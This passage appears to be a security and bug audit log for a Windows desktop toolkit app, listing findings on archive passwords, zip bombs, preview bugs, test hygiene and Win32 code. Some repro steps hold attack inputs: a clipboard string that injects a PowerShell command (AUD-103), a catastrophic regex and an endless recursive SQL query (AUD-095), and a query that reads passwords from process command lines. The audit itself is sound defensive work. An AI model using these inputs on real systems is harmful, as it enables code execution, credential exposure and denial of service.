- what: Add/Remove Password, Zip Files, Unzip, Archive Converter, Encrypt Files put the user's password into argv of qpdf/7z. Any process of the same user (or an admin tool/EDR/Task Manager "command line" column, WMI) can read it while the job runs. For Encrypt Files this is the only protection of the data.
- repro: run Encrypt Files on a big file and read `Get-CimInstance Win32_Process -Filter "Name='7z.exe'" | select CommandLine`.
- fix: qpdf: `--password-file`/`@argsfile` in a temp file with restricted ACL, deleted afterwards; 7-Zip has no password file option, so feed the password through stdin (`-p` without value prompts on a console) or document the limitation.
- effort: M
- reviewer id: TL-09
- **Status: PARTLY fixed (6G, Medium round)**, test/notes: qpdf passwords no longer on the command line (argsfile / password file). NOT FIXED: 7-Zip `-p` passwords (7-Zip has no password file, and `ctx.exec` has no stdin); the Encrypt note now warns about it

### AUD-080 | Medium | Encrypt Files → Decrypt fails whenever the archive contains a folder and the output folder is on another drive

- where: `tools/p2b.ts:1188-1193`, `fsops.rs:30-42` (`move_path`: cross-volume fallback only `if src.is_file()`).
- what: decrypted items are extracted into `%TEMP%\kit-tools` and moved to the output folder one by one with `movePath`. A directory move across volumes (temp on C:, output root on D:/network drive, a setting the app offers) returns the raw OS error (`os error 17`), after earlier top-level items were already moved, and the temp copy is then deleted: partial result and a cryptic message.
- repro: set output folder to another drive; Decrypt a `.7z` that contains a folder.
- fix: extract straight into a `ctx.out()` folder (7z `-o`), or implement a recursive copy+delete fallback in `move_path`.
- effort: S
- reviewer id: TL-10
- **Status: fixed (6G, Medium round)**, test/notes: untested (needs filesystem and Tauri commands)

### AUD-081 | Medium | Resize/Crop/Rotate/Convert Images silently drop all metadata (and re-encode JPEG with fixed 92-94 quality)

- where: `tools/images.ts:46` (`-map_metadata -1`), callers `:140,186,226,251`; notes at `:136` mention only transparency.
- what: Convert/Resize/Crop/Rotate always strip EXIF (date taken, camera, orientation baked in, copyright), and ffmpeg's mjpeg/webp/png encoders do not carry the ICC profile over `[INFERENCE for ICC: not tested]`, so wide-gamut photos can look duller. Rotate by 90° of a JPEG is a full lossy re-encode instead of a lossless transform. None of that is mentioned in the UI, only Compress Images says "removed".
- fix: say so in the notes, or copy tags back with ExifTool (`-tagsFromFile`) and keep the profile; offer a "keep metadata" switch.
- effort: M
- reviewer id: TL-11
- **Status: fixed (6G, Medium round)**, test/notes: notes only: tools now say the output is re-encoded and carries no metadata; no keep-metadata switch

### AUD-082 | Medium | Unzip Files / Archive Converter have no size or ratio limit (zip bomb fills the temp or output drive)

- where: `tools/docs.ts:245-265`, `tools/p2b.ts:1122-1146` (Archive Converter unpacks fully into `%TEMP%\kit-tools` first).
- what: any archive from outside is extracted without checking the declared unpacked size against free space or a limit. A 42.zip-style archive fills the system drive; Archive Converter does it on `C:` temp even when the output folder is elsewhere. 7-Zip itself neutralises `..`/absolute entry names (zip-slip) and no symlink option (`-snl`) is used, so path traversal was not found. [INFERENCE: bundled 7-Zip is 26.x per `engines.rs` test, so older symlink CVEs do not apply.]
- repro: extract a 10 GB-of-zeros `.zip` made of a few KB.
- fix: run `7z l -slt` first, sum `Size`, compare with free space (and a sane cap/ratio), refuse or ask.
- effort: M
- reviewer id: TL-12
- **Status: fixed (6G, Medium round; first attempt summed `ctx.exec` stdout, which keeps only the last 60 lines, so a normal multi-entry archive read as 0 bytes; corrected)**, test/notes: sizes are summed from the streamed `7z l -slt` lines (`ListingSizer`/`listedUnpackedSize` in `archiveguard.ts`, used by Unzip and the Archive Converter/Decrypt) and an incomplete listing with exit code 0 fails closed. tools-b.test.ts: >60-line listing, a real 7-Zip zip of 250 entries fed line by line, CRLF, fail-closed. Free-space check applies only on the Archive Converter/Decrypt path

### AUD-083 | Medium | Watermark PDF replaces unsupported characters with `?` without telling the user

- where: `tools/pdf.ts:69,303`.
- what: `winAnsi()` maps every character outside WinAnsi to `?`. A Cyrillic, Greek or CJK watermark ("ЧЕРНОВИК") is stamped as `????????` on every page and reported as success. (Fill PDF Form in `pdfedit.ts:160-181` correctly throws instead.)
- repro: Watermark PDF with text `ЧЕРНОВИК`.
- fix: reject with the same message as `fillForm`, or embed a Unicode font (fontkit + Segoe UI/Arial from C:\Windows\Fonts).
- effort: S
- reviewer id: TL-13
- **Status: fixed (6G, Medium round)**, test/notes: tools-b.test.ts

### AUD-084 | Medium | Reverse Video / Boomerang have no size guard (ffmpeg `reverse` buffers all decoded frames)

- where: `tools/video.ts:469-476` (no limit at all, only a note), `tools/p2b.ts:182-188` (60 s guard but no resolution guard).
- what: `-vf reverse` holds every frame in RAM: a 5-minute 1080p30 clip is ≈ 27 GB raw. ffmpeg exhausts memory, the machine swaps, other Kit jobs fail; the user only sees "Not enough memory. Try a shorter clip" after minutes (if at all).
- fix: estimate `duration*fps*w*h*1.5` (yuv420p) from `probe()` and refuse above e.g. 2 GB with a message, or reverse in segments.
- effort: S
- reviewer id: TL-14
- **Status: fixed (6G, Medium round)**, test/notes: tools-a.test.ts

### AUD-085 | Medium | Compress Images preview revokes the "before" image URL when the original is kept

- where: app/src/components/CompressImagesPreview.svelte:33-36, 111-116 (shared object), 41-42; lib/previewfile.ts (`revoke` = `URL.revokeObjectURL`)
- what: When the encoded result is not smaller (`keptOriginal`), `after` is set to the very same `ImageUrl` object as `before` (`const a = keptOriginal ? before! : await imageFileUrl(out)`). `revokeAfter()` runs BEFORE that line on every render. So on the next render (any option change) `after.revoke()` revokes the blob URL that `before` still uses. For a second "kept" result, `a = before` is already revoked. The Before image (and the After image, when kept) turns into a broken image, and `beforePath === f.path` prevents reloading it.
- repro: Compress Images, add an already well-compressed JPG (result >= original, same format, no max dimension). Preview shows "original kept". Move the quality slider: both images break and stay broken until another file is picked.
- fix: Don't alias. Either keep a `keptOriginal` flag and render `before.url` for the after side without storing it in `after`, or make `revokeAfter()` skip when `after === before`.
- effort: S
- reviewer id: UA-01
- **Status: fixed (6G, Medium round)**, test/notes: ui1.test.ts (`afterSide`)

### AUD-086 | Medium | Preview panels show the previous file's result against the new file

- where: app/src/components/CompressImagesPreview.svelte:48-63; AdjustImagePreview.svelte:42-55, 122-123; CompressPdfPreview.svelte:43-55, 113-116; CompressVideoPreview.svelte:52-82; StabilizePreview.svelte:53-74, 188-189
- what: Switching the previewed file (‹ ›) restarts the debounced render, but `after`/`before`/`stats`/`afterSize` from the old file stay on screen until the new render finishes (seconds for video, and always on error).
  - Images: `before` is replaced as soon as the new file loads, while `after` (the old file's encode) stays. CompareImages then shows new-before against old-after, with the size line computed as `afterSize` (old) against `file.size` (new). The slider shows two unrelated pictures. If the render fails, that mismatch stays together with the error.
  - Video/Stabilize: `meta` is only replaced after `probe()` returns. The render effect also depends on `file`, so it schedules a render with the new file and the old file's duration and sample window. With 300 ms of debounce it can fire first. The result is a bogus window (start beyond the real duration → empty sample → misleading error, or an estimate for the wrong length).
- repro: Add two different images to Compress Images, wait for the preview, click ›. The new original is shown against the old compressed picture with wrong "% smaller". For video: pick a 10-min and then a 20 s clip; the 20 s clip may render with start 240 s.
- fix: In the file-change effect, clear `after`, `stats`, `afterSize`, `keptOriginal`, `err` (revoking URLs), and set `meta = null` before probing so the render effect waits for fresh metadata.
- effort: S
- reviewer id: UA-04
- **Status: fixed (6G, Medium round)**, test/notes: component effect ordering, untested

### AUD-087 | Medium | Markup editor throws away annotations on paste/drop/Open without asking; Save/Copy failures are silent

- where: app/src/components/MarkupEditor.svelte:59-66, 71-89, 421-431
- what: `reset()` clears shapes and the whole undo history. It runs on any Ctrl+V that carries an image (the paste listener is on `window`), on every dropped file (`onDrop`), and on "Open". A stray Ctrl+V or drop after minutes of work destroys the annotations, and undo cannot bring them back. `save()` and `copy()` have no try/catch. A failed save (locked or read-only folder, clipboard busy) is an unhandled rejection with no message, so the user thinks it saved. `reveal(p)` failing after the "Saved" toast also rejects.
- repro: Annotate an image, press Ctrl+V with an image on the clipboard; everything is gone. Save to a folder you cannot write to: no message.
- fix: If `shapes.length`, ask before replacing (or keep the old state as one undo entry). Wrap save/copy in try/catch with `toast(...)`.
- effort: S
- reviewer id: UA-05
- **Status: fixed (6G, Medium round)**, test/notes: ui1.test.ts (prompt/message text only)

### AUD-088 | Medium | Allowed-folder picker accepts any folder, including drive roots, the profile and Kit's own data folder

- where: app/src/components/SettingsMcp.svelte:46-52
- what: `addFolder` stores whatever the dialog returns. Adding `C:\` or `C:\Users\<me>` gives every MCP client read access to everything and write access (as new files) everywhere. It would include Kit's data dir (`history.json` clipboard history, settings) and the Windows startup folder. Adding it is one click, and the UI explains nothing about the scope. UNC paths are also accepted by the UI even though the text says "no network paths". [INFERENCE] The Rust `mcp_canonical` may reject them at use time; not verified here.
- repro: Settings → MCP server → Add folder… → pick `C:\`.
- fix: Reject or warn (confirm dialog) for drive roots, `%USERPROFILE%`, `%APPDATA%`/`%LOCALAPPDATA%`, Kit's data dir, system folders and UNC paths. Show the resolved folder in the confirmation.
- effort: S
- reviewer id: UA-06
- **Status: fixed (6G, Medium round)**, test/notes: Rust `folders_that_must_not_be_allowed`, mcp.test.ts

### AUD-089 | Medium | Window Close button has no guard while jobs run or a recording is active

- where: app/src/components/TitleBar.svelte:43 (`win.close()`); no `onCloseRequested` handler and no `WindowEvent` handling in `src-tauri/src` (grep)
- what: Close exits the app immediately, even with running jobs (`running` count is shown in the same bar) or an active screen/audio recording (`rec.status === "recording"`). [INFERENCE] Child processes and in-flight output files are abandoned, and the recording is lost if it is only saved on Stop.
- repro: Start a long Compress Video job, or start a recording, then click ✕.
- fix: Intercept the close request. If `jobs` has a running entry or `rec.status === "recording"`, show a confirmation (Stop and save / Keep running / Cancel).
- effort: M
- reviewer id: UA-07
- **Status: fixed (6G, Medium round)**, test/notes: ui1.test.ts (`closePrompts`); handler untested

### AUD-090 | Medium | "Open" on job results shell-executes any output file type

- where: app/src/components/JobView.svelte:96; JobsDrawer.svelte (reveal only); backend `open_path` (src-tauri/src/lib.rs:526-531, ShellExecute, no extension check)
- what: The Open button calls `open_path` on the output path, which runs the default handler. For tools whose output file name/type comes from outside (Download via yt-dlp, Extract archive, unpack/convert tools), the file can be `.exe`, `.bat`, `.cmd`, `.ps1`, `.js`, `.vbs`, `.hta`, `.lnk`, `.scr` or `.msi`. One click on "Open" in Kit then runs it. [INFERENCE] Reachability depends on which tools can emit such a file (Extractor from an untrusted archive is the obvious one).
- repro: Extract an archive containing `report.bat` with the Extractor tool, then press Open next to the result.
- fix: In the UI, show "Show in folder" instead of Open for executable/script extensions (and have `open_path` refuse them, with an explicit "Run anyway" path if wanted).
- effort: S
- reviewer id: UA-08
- **Status: fixed (6G, Medium round)**, test/notes: Rust `open_path_refuses_runnable_files`, rustfs.test.ts

### AUD-091 | Medium | Environment Variables: saving one scope silently discards unsaved edits in the other scope; system saves have no confirmation when elevated

- where: app/src/components/tools/system/EnvVarsTool.svelte:52-70 (`load`), :165-183 (`save`), :262 (Refresh button), :168 (confirm only when `!elevated`)
- what: `save()` calls `load()`, which re-reads both scopes and replaces `draft` for user and system. Pending changes in the tab you are not saving (the tab shows a "•" marker) are discarded without notice. The Refresh button does the same, with no confirmation. Saving System variables asks for confirmation only when Kit is not elevated, so an elevated Kit writes machine-wide variables without any confirmation.
- repro: Edit a system variable (don't save), switch to User, edit another variable, click Save. The system edit is gone.
- fix: Reload only the saved scope (or keep the other scope's draft). Ask before Refresh or load when `changes.user.length || changes.system.length`. Always confirm system-scope writes.
- effort: S
- reviewer id: UB-04
- **Status: fixed (6G, Medium round)**, test/notes: ui1.test.ts (`applyRead`, `systemSaveQuestion`)

### AUD-092 | Medium | Auto Blur: "Stop" does nothing for photo batches, and files with zero detections are saved as "blurred" without any warning

- where: app/src/components/tools/ai/BlurFacesTool.svelte:441 (`stop`), :338-346 (`exportImage`), :395-420 (`run`), :512 (Stop button shown whenever `batch || step`)
- what:
  1. `stop()` only calls `stopper?.stop()`. Photos never create a `Stopper`, so the visible Stop button is inert during an image batch, and the user can't cancel a long batch (model download plus detection per file).
  2. `exportImage` writes `<name>-blurred.<ext>` even when no box passed the thresholds. The result is the original pixels (metadata stripped) under a "blurred" name, and the toast says "Saved N files". For a privacy tool, "saved as blurred" with nothing hidden is a dangerous false assurance. This is especially likely for people, plates and text.
- repro: Add 20 photos, press "Hide in all 20", press Stop: it keeps going. Add a photo with no faces: a "-blurred" copy is written and reported as success.
- fix: Keep a `cancelled` flag checked per item in `run()`, set by Stop. Count files with zero hidden regions and warn (or skip) in the summary toast ("3 files had nothing to hide").
- effort: S
- reviewer id: UB-06
- **Status: fixed (6G, Medium round)**, test/notes: ui2.test.ts (`batchSummary`); Stop/skip logic untested

### AUD-093 | Medium | Song ID link scan keeps running after you leave the tool

- where: app/src/components/tools/SongIdTool.svelte:181-186 (`onDestroy` handles only the file flow), :654-770 (`identifyLink`)
- what: `onDestroy` cancels the file identification but not the link flow. A running scan ("Scan whole video" can take many minutes) continues in the background: yt-dlp downloads, ffmpeg decodes, and a fingerprint request goes to Shazam every few seconds. Nothing in the UI shows it or can stop it. `linkGen` is only bumped by an explicit Cancel.
- repro: Link tab → check a link → "Scan whole video" → switch to another tool.
- fix: In `onDestroy` call `cancelLink()` (and `linkReset` for checks in flight).
- effort: S
- reviewer id: UB-07
- **Status: fixed (6G, Medium round)**, test/notes: untested (component lifecycle)

### AUD-094 | Medium | Duplicates: overlapping folders create false duplicates and block removal; Stop returns partial results as if complete

- where: app/src/components/tools/DuplicatesTool.svelte:41-54 (`scan`), :87 (`allSelectedGroup`), :171 (Stop), :54-56 (O(n²) grouping)
- what:
  1. `expandPaths` doesn't de-duplicate. Adding a folder and its subfolder lists the same physical path twice, so it is "hashed" twice and reported as a duplicate of itself. The keep rule then selects the same path for removal. `allSelectedGroup` correctly refuses, but this blocks the entire "Move to Recycle Bin" action with "Every copy of a file is selected" until the user finds and unticks that row.
  2. Stop sets `cancel`, and the loop `break`s. The summary then reads "N files checked · X sets of duplicates" exactly like a complete scan. The hashing of the current file also isn't aborted.
  3. `bySize.set(f.size, [...(old), f])` copies the array for every file. With tens of thousands of same-size files (empty files with "Ignore under 0 KB", fixed-size blobs, thumbnails) this is quadratic and freezes the UI.
  4. Hard links and symlinks to the same data are treated as duplicates. Removing one frees nothing.
- repro: Add `D:\Photos` and `D:\Photos\2024`. Scan: duplicates list includes every file of 2024 twice, and the remove button refuses.
- fix: De-duplicate paths case-insensitively (and canonicalise) before grouping. Use `push` into the map's array. Show "Stopped: partial results" and disable removal on partial scans. Pass a cancel to `hashFile`.
- effort: S
- reviewer id: UB-08
- **Status: PARTLY fixed (6G, Medium round)**, test/notes: ui2.test.ts (`sizeCandidates`); overlapping folders and Stop-as-partial fixed. NOT FIXED: aborting the hash of the file in flight (no cancel hook in `native.rs`), hard links/symlinks still count as duplicates

### AUD-095 | Medium | Regex tester freezes the whole app on catastrophic patterns (same for the Diff tool and SQL tab)

- where: app/src/components/tools/RegexTool.svelte:22-36 and :46-49 (`matches`, `replaced` derived on the UI thread); app/src/components/tools/DiffTool.svelte:42-53 (`diffChars`/`diffWordsWithSpace` on huge inputs); app/src/components/tools/SqliteViewerTool.svelte:160-170 (`runSql`)
- what: Every keystroke re-runs the user's regex on the UI thread with no time limit. A pattern like `(a+)+$` against the sample or any text containing a long run of `a`, pasted from a web page, hangs the app until killed. The same is true for the SQL tab: `checkReadOnly` allows `WITH RECURSIVE c(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM c) SELECT count(*) FROM c`, which loops forever inside synchronous sql.js (no progress handler, no worker, no cancel). The Diff tool in characters mode on 1 MB texts is O(ND) and blocks too.
- repro: Regex tool: pattern `(a+)+$`, text `aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa!`. SQL tab: run the recursive CTE above.
- fix: Run regex evaluation in a worker with a timeout (terminate on overrun) and run on explicit action or debounce. Run sql.js in a worker with a terminate-able Run button and a Cancel. Cap diff size or move it to a worker.
- effort: M
- reviewer id: UB-09
- **Status: fixed (6G, Medium round)**, test/notes: ui2.test.ts + ui2.worker.ts (catastrophic regex, endless recursive CTE stopped)

### AUD-096 | Medium | Remove Background / Auto Blur keep every decoded image and its blob URL alive (unbounded memory on big batches)

- where: app/src/components/tools/ai/RemoveBgTool.svelte:31-33, :87-95, :119-128 (`imgs`, `segs`, `small` maps; `remove`/`clearAll` don't revoke `img.src`); app/src/components/tools/ai/BlurFacesTool.svelte:36, :170-180, :240-250
- what: Each added file is decoded to a full-resolution `HTMLImageElement` held in a Map until the list is cleared; in RemoveBg also a full mask and a down-scaled canvas per item. `saveAll` over hundreds of 24 MP photos retains all of them. The images come from `loadImagePath`, which creates a blob URL; removing an item or "Clear" deletes the map entry but never calls `URL.revokeObjectURL(img.src)`, so the file bytes also stay in the blob store for the life of the app.
- repro: Add 200 large JPEGs to Remove Background and "Save all".
- fix: Load and release per item during batch export (decode, process, `revokeObjectURL`, drop). Keep only the selected item's data. Revoke on remove/clear/destroy.
- effort: M
- reviewer id: UB-12
- **Status: fixed (6G, Medium round)**, test/notes: the blob-URL part of the finding was wrong (already revoked on load); the real leak, decoded images kept per batch item, is fixed; untestable in node

### AUD-097 | Medium | Spectrogram: looping a tiny selection schedules hundreds of thousands of audio nodes and hangs the UI

- where: app/src/components/tools/spectrogram/player.ts:50-95 (`play`, `pump`); app/src/components/tools/SpectrogramTool.svelte (`onUp` keeps any selection ≥ `2 × spp`, with `MIN_SPP = 0.125`)
- what: With "Loop" on, `pump` keeps queueing the loop range until 6 s of audio are scheduled. For a selection of a few samples, each pass creates a 1-frame `AudioBufferSource`, which needs about 288,000 nodes at 48 kHz before `nextTime - currentTime >= AHEAD`. The loop is async but cache hits resolve in microtasks, so it starves rendering and consumes memory. A zoomed-in selection of 1-2 frames passes the `loop.end - loop.start >= 1` check.
- repro: Zoom to maximum, drag a selection of a couple of samples, enable Loop, press Play.
- fix: Require a minimum loop length (e.g. 20 ms), and in `pump` concatenate the loop range repeatedly into one buffer of at least `CHUNK` frames before scheduling.
- effort: S
- reviewer id: UB-13
- **Status: fixed (6G, Medium round)**, test/notes: ui2.test.ts (`looplan`)

### AUD-098 | Medium | Release packaging copies whatever is in src-tauri/bin (a developer build can ship yt-dlp.exe and stray binaries)

- where: app/src-tauri/tauri.conf.json:34-40 (globs `bin/*.exe`, `bin/*.dll`, `bin/*.txt`); app/scripts/build-portable.mjs:30-45; app/scripts/portable-test.mjs:48 (the only check that no yt-dlp.exe is packaged, and CI never runs it)
- what: the README promises yt-dlp is not in the installer. In this working tree `src-tauri/bin` contains `yt-dlp.exe` (fetched with `--with-yt-dlp`), so a local `tauri build` and `build-portable.mjs` would bundle it. CI is clean only because it does not pass `--with-yt-dlp`. Any other `.exe/.dll/.txt` left in `bin` is shipped too.
- repro: `ls app/src-tauri/bin` shows `yt-dlp.exe`; `npx tauri build` + `node scripts/build-portable.mjs`.
- fix: list the resources explicitly (or have both builds fail when `bin/` has an unexpected file); run `portable-test`'s package assertions as a step in release.yml.
- effort: S
- reviewer id: TS-07
- **Status: fixed (6G, Medium round)**, test/notes: scripts-hygiene.test.ts; not verified with a real `tauri build`

### AUD-099 | Medium | Unit suites have no runner, are not in CI and are not type-checked

- where: app/package.json:5-10 (no `test` script, no `engines`); app/tsconfig.json:15 (`include: src/**` only); app/scripts/unit/*.test.ts (39 files, each started by hand with `node file.ts`)
- what: the "38 unit suites" claim in app/README.md has to be run manually, one file at a time; the actual count is 39 files. Their `.ts` is run by Node type stripping (needs Node ≥ 22.18; README says "22 or newer"), so type errors in tests never surface (`svelte-check` ignores `scripts/`). Many files use a home-made `check()` that only works if its trailing `process.exit(fails ? 1 : 0)` is present; the 14 that rely on thrown asserts exit non-zero correctly, so I found no always-green file except for the deliberate XFAIL file (TS-01..04).
- repro: `npm run check` is green even when a test file has type errors; no command runs all suites.
- fix: add `"test": "node --test scripts/unit/"` (or a small loop), add `engines.node >= 22.18`, include `scripts/unit` in a second tsconfig for svelte-check/tsc, run it in CI.
- effort: S
- reviewer id: TS-09
- **Status: fixed (6G, Medium round)**, test/notes: `npm run test:unit`, `npm run check:tests`; release.yml runs both

### AUD-100 | Medium | E2E scripts mutate the developer's real app state and are not crash-safe

- where: app/scripts/cdp.mjs:35-55 (`useTestSettings` sets `outputRoot`, `openWhenDone=false`, `setupVersion = 999`); app/scripts/e2e.mjs:~263-363 (`process.on("exit", () => {})` is a no-op; the restore at the end is not in `finally`, and the round-trip blocks after the case loop have no try); app/scripts/download-test.mjs, reveal-test.mjs, p2b-ui-test.mjs, etc. (connect to whatever Kit is on port 9333, which is the dev profile in `%LOCALAPPDATA%\app.kit.tools`)
- what: if a script throws after `useTestSettings` (any uncaught CDP error, Ctrl+C), the real settings keep `setupVersion=999` (first-run/“what's new” setup never shows again) and the test output folder as the user's output root. Only engine-update-test and ytdlp-ondemand-test refuse to run against real state. `runTool` loops `while (job.status === "running")` and `cdp.mjs send()` has no timeout, so a stuck job or a reload during `evaluate` hangs the run forever.
- repro: kill e2e.mjs mid-run, open Settings.
- fix: wrap the body in try/finally (and register SIGINT), time-box `runTool`/`send`, require `KIT_DATA_DIR`/a test profile like the engine tests do.
- effort: M
- reviewer id: TS-10
- **Status: fixed (6G, Medium round)**, test/notes: scripts-hygiene.test.ts; no isolated app profile (Kit has no data-dir override); scripts not run

### AUD-101 | Medium | Tests delete the user's installed AI models and download real ones

- where: app/scripts/ai-test.mjs:115 (`deleteModel("whisper-tiny")` then downloads 74 MB), ai-transcribe-test.mjs:53 (deletes `whisper-cpp-cpu`, `whisper-tiny`), ai-vision-test.mjs:200 (`yunet`), autoblur-test.mjs:220 (`yolox-coco`)
- what: no guard like the engine tests have; running the AI suites against a normal dev profile removes models the user installed and does not reinstall them (only setup-test restores `yunet`). Several suites also hit real hosts (download-test.mjs: YouTube; print-check.mjs: example.com; system-test.mjs:~306 "real Cloudflare"; song-id-test.mjs: real recognition service; model downloads from Hugging Face/GitHub).
- fix: point `KIT_MODELS_DIR`/data dir at `test/out`, mark network tests, skip them unless `--online`.
- effort: M
- reviewer id: TS-11
- **Status: fixed (6G, Medium round)**, test/notes: scripts-hygiene.test.ts; AI test scripts need `KIT_MODELS_DIR` (debug builds) and `--online`

### AUD-102 | Medium | mcp-test rotates the user's real MCP HTTP token and never restores it

- where: app/scripts/mcp-test.mjs:~278 (`mcpToken(true)`), finally block ~296-303
- what: the finally block restores settings and the log but not the token. After a run every configured agent that uses the HTTP endpoint gets 401 until the user re-pastes the new token. The test also binds the fixed ports 39877 (and 39878 in mcp-sdk-test), clears the user's MCP log and creates a junction in a temp folder (`mklink /J`) whose removal depends on a `cmd /c rmdir` that is not checked before `rmSync(ALLOWED, {recursive:true})`; a leftover junction from an aborted earlier run (line 35 `rmSync(ALLOWED...)` runs before the junction exists) is followed by `rmSync` only if Node recurses through junctions [INFERENCE: Node 24 does not, not tested].
- fix: save and restore the token (or use a throwaway profile), pick a free port, assert the junction is gone before deleting.
- effort: S
- reviewer id: TS-12
- **Status: fixed (6G, Medium round)**, test/notes: mcp-test skips token rotation unless `--rotate-token`

### AUD-103 | Medium | system-test restores the clipboard by pasting it into a PowerShell here-string

- where: app/scripts/system-test.mjs:~333-362 (`Set-Clipboard -Value @'\n${prevClip}\n'@`)
- what: clipboard content is in the threat model. If the clipboard text contains a line `'@` followed by commands, running the test executes them (PowerShell code injection from a copied web page). It also appends a newline, loses non-text clipboard contents (images, files) and replaces them with the marker text when `prevClip` is empty. Wi-Fi, Startup, Tweaks, Presentation, Mouse and Display cases mutate real system state; most restore in `finally`, but the Tweaks case first runs `tweaksUndo("clock-seconds")` for a tweak the user may have enabled through Kit and never re-applies it.
- repro: copy `x\n'@\nStart-Process calc\n@'` then run `node scripts/system-test.mjs`.
- fix: save/restore with `Get-Clipboard`/`Set-Clipboard` through a temp file or the Win32 API (or skip when the clipboard is not plain text); snapshot and restore the tweak state.
- effort: S
- reviewer id: TS-13
- **Status: fixed (6G, Medium round)**, test/notes: scripts-hygiene.test.ts (`clip-snapshot.mjs`)

### AUD-104 | Low | Win32 magic numbers instead of named `windows` constants (project rule)

- where: lib.rs:47 (`CREATE_NO_WINDOW` = 0x0800_0000 redefined in lib.rs and exiftool.rs:15), :308 (`0x400` for `FILE_ATTRIBUTE_REPARSE_POINT`); fsops.rs:194 (`ty != 2 && ty != 3`, use `DRIVE_REMOVABLE`/`DRIVE_FIXED`); native.rs:124 (`h.0 as isize > 32`); clipboard.rs:104 (`13`), :128 (`8`), :183, :193, :204 (`set_data(13|8, …)`; use `CF_UNICODETEXT`/`CF_DIB`), :165 (`PROCESS_NAME_FORMAT(0)`, use `PROCESS_NAME_WIN32`); tts.rs/native.rs duplicate `winrt_init`
- what: The rule "Win32 only via named windows-crate constants" is broken in several places.
- repro: n/a (code review)
- fix: Import the named constants (`windows::Win32::System::Threading::CREATE_NO_WINDOW`, `Win32::System::Ole::CF_*`, `Win32::Storage::FileSystem::{DRIVE_FIXED, DRIVE_REMOVABLE, FILE_ATTRIBUTE_REPARSE_POINT}`) and share one `winrt_init`.
- effort: S
- reviewer id: RC-17

### AUD-105 | Low | Global hotkey accepts Shift-only and Shift+letter combinations

- where: app/src-tauri/src/hotkey.rs:128-150 (`parse_accel`)
- what: Only "at least one modifier" is required, so `Shift+A` or `Shift+5` registers as a system-wide hotkey and swallows normal typing in every application (RegisterHotKey consumes the key). `Ctrl++` cannot be entered because empty parts are filtered. There is also no rejection of combinations Windows reserves.
- repro: Settings → global shortcut `Shift+A`. Typing a capital A anywhere opens Kit.
- fix: Require Ctrl/Alt/Win (Shift alone is not enough) unless the key is an F-key.
- effort: S
- reviewer id: RC-18

### AUD-106 | Low | `list_dir` reports symlinked/junctioned folders as files

- where: app/src-tauri/src/fsops.rs:101-122
- what: `DirEntry::metadata()` does not follow links, so a directory symlink or junction has `is_dir: false` and the link's size. Organize Folder / Find Duplicates treat it as a file (hash fails, or the link itself is moved or recycled).
- repro: Create a junction in a folder, run Organize Folder.
- fix: Return `is_link`/`is_dir` from `symlink_metadata` plus a follow-up `metadata()`, and let the UI skip links.
- effort: S
- reviewer id: RC-19

### AUD-107 | Low | Clipboard capture holds the global lock during image decode and disk writes; one panic poisons it for good

- where: app/src-tauri/src/clipboard.rs:265-293 (`capture`), :316-350 (`spawn_watcher`), every `STORE.lock().unwrap()`
- what: `capture()` takes `STORE` and then runs `dib_to_png` (BMP decode + PNG encode of up to 40 MP) and `save()` (rewrites the whole history JSON, up to 100 entries × 4 MB) under the lock, so `clipboard_list` from the UI blocks. A panic inside decode would poison the mutex: the watcher thread dies and every later `clipboard_*` command panics on `unwrap()` until restart. `read_dib` and `read_text` also open the clipboard separately and `read_dib` forces delayed rendering of a 64 MB DIB on every text copy (Excel/Word), which stalls the source app. `set_data` leaks the `HGLOBAL` when `GlobalLock` or `SetClipboardData` fails.
- repro: [INFERENCE] Copy a 30 MP screenshot repeatedly with the history window open: list calls stall.
- fix: Decode and write outside the lock, wrap `capture` in `catch_unwind`, use `lock().unwrap_or_else(PoisonError::into_inner)`, call `IsClipboardFormatAvailable` before reading each format, and free the handle on failure.
- effort: S
- reviewer id: RC-20

### AUD-108 | Low | OCR errors are cryptic and oversize images are not checked

- where: app/src-tauri/src/native.rs:48-80 (`ocr`), ocrwords.rs:28-60 (`ocr_words`)
- what: Neither function checks the image against `OcrEngine::MaxImageDimension` (the comment says "the caller must make sure"; `ocr_words_image` has no such caller contract at all), so a large image returns a raw "The parameter is incorrect." Language errors in `ocr` use the plain HRESULT message while `ocr_words` has a friendly one; a missing user-profile OCR language gives a null-engine error. `winrt_init` is repeated on every call.
- repro: OCR a 6000×4000 scan.
- fix: Compare `bmp.PixelWidth()/PixelHeight()` with `MaxImageDimension()` and return a clear message (or downscale); share the language error text.
- effort: S
- reviewer id: RC-21

### AUD-109 | Low | Hidden-file and single-instance details

- where: native.rs:366-372 (`announce_running`), lib.rs:632-646 (no single-instance plugin), native.rs:337-359 (`ensure_webview2`)
- what: The `Local\Kit.Running` mutex is created with default security and without checking `ERROR_ALREADY_EXISTS`; any process in the session can create it first so `kit-mcp.exe` thinks Kit runs and never starts it. A second Kit instance can also start (two clipboard watchers, two MCP servers fighting for the port). `ensure_webview2` exits the process on any failure of `GetAvailableCoreWebView2BrowserVersionString`, even a transient one, and never frees the returned string.
- repro: Start Kit twice.
- fix: Use `tauri-plugin-single-instance`, and have `kit-mcp` also verify the process via the MCP port/token.
- effort: S
- reviewer id: RC-23

### AUD-110 | Low | Small correctness gaps in reading, hashing and parsing

- where: lib.rs:360 (`read_text` is lossy), :587 / native.rs:293-332 (`hash_file`), crypto.rs:66-70 (`valid_path`), clipboard.rs:171 (`trim_end_matches(".exe")`), pdfimg.rs:158-210 (`extract_pdf_images`)
- what: `read_text` converts invalid UTF-8 and UTF-16 files to U+FFFD with no notice, and a tool that writes the text back corrupts the file. `hash_file` returns an empty map for unknown algorithm names and cannot be cancelled. `valid_path` blocks `..` but allows `%2e%2e` (host is fixed, so harmless). The clipboard `source` leaves "NOTEPAD.EXE" unstripped (case-sensitive match). `extract_pdf_images` writes extracted JPEG/PNG with no `/Decode` handling, so inverted-decode gray images come out inverted.
- repro: n/a
- fix: Return an error for undecodable text (or a `lossy` flag), validate algorithm names, add a cancel flag to `hash_file`, make the `.exe` strip case-insensitive, honour `/Decode [1 0]`.
- effort: S
- reviewer id: RC-24

### AUD-111 | Low | Task Scheduler enumeration releases COM objects after CoUninitialize

- where: system.rs:1953-2010 (collect_startup_tasks)
- what: `CoUninitialize()` is called while `svc`, `root`, `tasks` (and early returns while `svc` is alive) are still in scope; their `Release` runs after COM is torn down [INFERENCE: can crash or hang]. Only the root folder is scanned, so tasks in sub-folders (non-`\Microsoft`) are missed.
- fix: Wrap in an inner scope and call `CoUninitialize` after it; only uninitialize when `CoInitializeEx` succeeded.
- effort: S
